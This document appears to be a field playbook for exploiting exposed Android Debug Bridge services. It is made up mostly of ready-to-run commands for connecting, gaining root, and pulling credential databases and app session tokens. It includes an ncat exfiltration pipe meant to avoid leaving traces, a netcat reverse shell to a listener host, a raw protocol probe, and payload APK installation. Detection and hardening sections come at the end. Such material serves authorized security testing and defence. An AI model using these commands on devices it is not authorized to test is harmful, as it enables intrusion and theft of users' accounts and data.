# Field Playbook: Android Debug Bridge (ADB) Exploitation & Assessment

## Reconnaissance — Fingerprinting ADB Endpoints

**When to use:** During external or internal asset discovery, when port 5555 or dynamic wireless-debugging ports appear in scan output, or when hunting for containerized Android instances (Redroid, Cuttlefish, emulators) publishing ADB.

1. Confirm the service fingerprint with a port scan. Look for the ADB banner and the device/model fields.

```
nmap -sV -p 5555 --script banner <target>
```

2. Recognize the nmap fingerprint signature:

```
PORT STATE SERVICE VERSION
5555/tcp open adb Android Debug Bridge device (name: msm8909; model: N3; device: msm8909)
```

3. Distinguish classic TCP mode (port 5555, `adb tcpip`) from Android 11+ Wireless debugging (dynamic port, TLS-paired, discovered via mDNS). Do not assume 5555 on modern devices.

4. Check whether the host is publishing ADB on all interfaces — a container publishing `0.0.0.0:5555` is critical, `127.0.0.1:5555` is not externally reachable.

```
docker ps --format '{{.Names}}\t{{.Ports}}' | grep -E '5555|adb'
ss -ltnp | grep 5555
```

5. Enumerate mDNS ADB services on the local segment to find wireless-debugging endpoints.

```
adb mdns services
```

## Establishing a Connection

**When to use:** Once a reachable ADB endpoint is confirmed and you want an interactive shell or authenticated channel.

1. Connect in classic mode (default port 5555):

```
adb connect 10.0.0.5:5555
```

2. Verify the transport state — it must read `device`, not `unauthorized` or `offline`.

```
adb devices -l
```

3. Obtain a shell and immediately establish privilege and build context.

```
adb shell
whoami; id; getprop ro.debuggable ro.secure service.adb.tcp.port
```

4. Attempt root. This succeeds on `eng`/`userdebug` builds, many emulators, TVs, STBs, and development kits.

```
adb root || true
```

5. Preconditions to know before proceeding:
   - `ro.adb.secure=1` → USB RSA auth is required; you need a pre-authorized host key or a completed wireless-debugging pairing.
   - Unauthenticated `adbd` (vendor images, eng builds, emulators, dev kits) → you land directly in a `shell` or `root` shell.
   - Android 11+ wireless debugging → requires the one-time 6-digit pairing code displayed on the device.

## Wireless Debugging Pairing (Android 11+)

**When to use:** The target exposes wireless debugging over mDNS, or you have UI/physical access to enable it and read the pairing code (physical access, MDM misconfiguration, or an operator-authorized test device).

1. On the device: Developer options → Wireless debugging → Pair device with pairing code. Note the 6-digit code and the pairing port.

2. Discover the pairing endpoint and pair from your host (same L2 network, mDNS permitted).

```
adb pair 10.0.0.5:37129
adb mdns services
```

3. Connect to the paired service port.

```
adb connect 10.0.0.5:41873
```

4. Recognize the mDNS service names and what each means:

| mDNS service | Purpose |
|---|---|
| `_adb-tls-pairing._tcp` | pairing |
| `_adb-tls-connect._tcp` | paired connect |
| `_adb._tcp` | legacy/plain |

5. Fallback when mDNS is filtered but a USB cable or local access exists: enable classic TCP mode from the host.

```
adb tcpip 5555
adb connect 10.0.0.5:5555
```

Precondition: this persists only until reboot and requires an already-authorized USB session.

## Privilege and Context Validation

**When to use:** Immediately after obtaining a shell, to decide whether to use `run-as` or direct `/data` access, and to establish the security boundary of the session.

1. Dump identity, SELinux state, and build fingerprinting in one pass.

```
id; getenforce; getprop ro.build.type ro.product.model ro.build.fingerprint
```

2. Check the ADB-specific properties that decide authentication requirements.

```
getprop ro.debuggable; getprop ro.secure; getprop ro.adb.secure; getprop service.adb.tcp.port
```

3. Interpret:
   - `ro.build.type=user` + `ro.debuggable=1` → `run-as` viable for debuggable apps.
   - `ro.build.type=eng`/`userdebug` → `adb root` typically works.
   - `ro.adb.secure=1` → RSA auth enforced on USB transport.
   - `getenforce` = `Enforcing` → root sessions are still SELinux-constrained; `Permissive` widens access.

## Data Enumeration Without Root

**When to use:** You have a plain `shell` (uid 2000) and need app-private data for apps flagged as debuggable.

1. List third-party packages and their APK paths.

```
pm list packages -3
pm path com.example.target
```

2. Identify which third-party apps are debuggable (trial and error with `run-as`, or check for `android:debuggable="true"` in the pulled APK).

3. Exfiltrate the app's private directory over a socket, avoiding `sdcard` writes that leave traces.

```
# On host
ncat -lvp 9000 > dump.tar
# On device
run-as com.example.target sh -c 'cd /data/data/com.example.target && tar cf - .' | ncat 10.0.0.1 9000
```

4. Alternative with `sdcard` staging when sockets are blocked:

```
run-as com.example.target sh -c 'cd /data/data/ && tar cf - .' | tar xf - -C ./loot/
```

## Data Enumeration With Root

**When to use:** `adb root` succeeded or `su` is available, and you want the full `/data` tree including AccountManager, Wi-Fi config, and all app databases.

1. Stage to shared storage, then pull.

```
adb shell "cp -a /data/data/ /sdcard/"
adb shell "exit"
adb pull "/sdcard/data/"
```

2. Target high-value artifacts directly:

| Path | Contents |
|---|---|
| `/data/system/users/0/accounts.db` | AccountManager accounts, tokens |
| `/data/misc/wifi/` | saved network configs, keys (older builds) |
| `/data/data/<pkg>/databases/*.db` | app SQLite databases |
| `/data/data/<pkg>/shared_prefs/*.xml` | app secrets, session tokens |
| `/data/misc/adb/adb_keys` | trusted ADB host keys (root) |

3. Pull individually for a targeted collection:

```
adb shell "ls -la /data/system/users/0/"
adb pull /data/system/users/0/accounts.db
```

4. Note that Chrome/Chromium cookie and credential stores are encrypted against the keystore and are typically not recoverable without the unlock credential or root plus keystore work.

## Code Execution and Payload Delivery

**When to use:** To run an APK under test, drive an existing app's component directly, or trigger an exported broadcast without a UI session.

1. Install a test payload with all declared runtime permissions pre-granted.

```
adb install -r -g payload.apk
```

2. Launch the main activity.

```
adb shell monkey -p com.example.target -c android.intent.category.LAUNCHER 1
```

3. Start components directly — requires knowing the exported component name.

```
adb shell am start -n com.example.target/.MainActivity
adb shell am startservice -n com.example.target/.MyService
adb shell am broadcast -a com.example.target.ACTION
```

4. Preconditions: the component must be exported or launched from a privileged/root context; `-g` only grants permissions the APK declares in its manifest.

## Port Forwarding and Pivoting

**When to use:** To reach a service bound only to loopback on the device (SSH daemon, app debug server), or to make a host-side listener reachable from device processes.

1. Forward host → device to access a device-local service.

```
adb forward tcp:2222 tcp:22
adb forward tcp:8081 tcp:8080
```

2. Reverse device → host so device apps reach a service on your host as `127.0.0.1`.

```
adb reverse tcp:1080 tcp:1080
```

3. Pivot further once inside: from the device shell, tunnel out with SSH or netcat to your listener.

```
adb shell "nc 10.0.0.1 4444 -e /bin/sh"
```

4. Precondition: `adb forward`/`adb reverse` require a working authorized connection only — root is not required.

## Raw ADB Protocol Probing

**When to use:** To confirm that an unresponsive or non-standard port is genuinely ADB (vs. an unrelated service), when the ADB client cannot connect, or to triage scanning activity during incident response.

1. Send the CNXN probe and inspect the first four response bytes for `AUTH` or `CNXN`.

```
probe=434e584e01000001000010000600000032020000bcb1a7b1686f73743a3a
printf '%s' "$probe" | xxd -r -p | nc -w 1 | xxd -g1
```

2. Interpret the response: `AUTH` = authentication required, `CNXN` = no authentication challenge, anything else = not ADB.

3. Understand the boundary: a protocol response is **not** compromise. Real access still requires one of:
   - a reachable endpoint with authentication disabled,
   - an attacker-controlled ADB key already present in `/data/misc/adb/adb_keys`,
   - a successful wireless-debugging pairing.

4. Distinguish privilege levels: a normal shell is limited by Android permissions and SELinux; root or working `su` additionally allows granting protected permissions, enabling an Accessibility service, changing ADB properties, and placing an APK under a system-app path.

## Worm-Like Propagation and Fan-Out Detection

**When to use:** During incident response to an Android implant that self-propagates, or to characterize the scanning behavior of a suspected mobile RAT.

1. Recognize the propagation model: an implant implements the ADB wire protocol itself, accepts an operator-supplied `IP:port` or discovers `_adb._tcp`, `_adb-tls-connect._tcp`, and `_adb-tls-pairing._tcp` via mDNS, expands a target address to a `/16`, performs a fast TCP-connect sweep, then sends an ADB CNXN probe to responsive endpoints.

2. Identify hosts answering `AUTH` or `CNXN` — these become candidates for the raw client that handles authentication, TLS negotiation, stream open/write/close, and shell services.

3. Correlate the ADB configuration on an already-authorized device against unexpected artifacts.

```
adb -s 10.0.0.5:5555 shell 'id; getenforce; getprop ro.adb.secure service.adb.tcp.port'
adb -s 10.0.0.5:5555 shell 'settings get global adb_enabled; settings get global adb_wifi_enabled'
adb -s 10.0.0.5:5555 shell 'settings get secure enabled_accessibility_services'
adb -s 10.0.0.5:5555 shell 'pm list packages -f -3; ss -ltnp'
adb -s 10.0.0.5:5555 shell 'ls -l /data/misc/adb/adb_keys 2>/dev/null'
```

4. Look for the key indicators of compromise: an Accessibility service enabled by an unknown package, a non-root APK in a system-app path, unexpected listeners, and a device whose `adb_keys` file contains an unfamiliar key.

5. Precondition: the `adb_keys` listing typically requires root.

## Containerized Android Exposure

**When to use:** The target is a containerized Android deployment (Redroid and similar) rather than physical hardware, and you are assessing externally published ADB.

1. Determine the published binding.

```
docker ps --format '{{.Names}}\t{{.Image}}\t{{.Ports}}'
ss -ltnp | grep -E '5555'
```

2. Treat `0.0.0.0:5555` as internet-exposed ADB: the container's `/data` is persistent, so artifacts planted by an attacker survive container restarts.

3. Remediate by rebinding to loopback and reaching ADB through an authenticated tunnel instead of publishing it.

```
docker run -p 127.0.0.1:5555:5555 ...
ssh -L 5555:127.0.0.1:5555 user@host
```

## Hardening and Detection

**When to use:** On devices or hosts you administer, or when building detections for an ADB-focused threat model.

1. Assume any reachable TCP `adbd` is critical risk. Disable ADB and wireless debugging when not needed and revoke USB debugging authorizations in Developer options.

2. Disable the TCP listener and the daemon.

```
settings put global adb_enabled 0
setprop service.adb.tcp.port -1
stop adbd; start adbd
```

Alternative to `setprop`: `adb usb` puts the transport back into USB-only mode.

3. Block inbound TCP/5555 and mDNS-based ADB discovery on untrusted segments; do not permit `_adb._tcp` records to traverse the network.

4. Alert on fan-out behavior: one Android or container source scanning many hosts on the same candidate ADB port, especially when connections begin with the CNXN probe above. This combines discovery, scanning, and protocol confirmation into a higher-confidence signal than any single event.

5. Inventory insecure builds fleet-wide.

```
adb shell 'getprop ro.debuggable; getprop ro.build.type; getprop ro.adb.secure'
```

6. Use internet-wide search for exposed instances.

| Query | Purpose |
|---|---|
| `android debug bridge` | banner search |
| `port:5555 product:"Android Debug Bridge"` | product-tagged ADB instances |
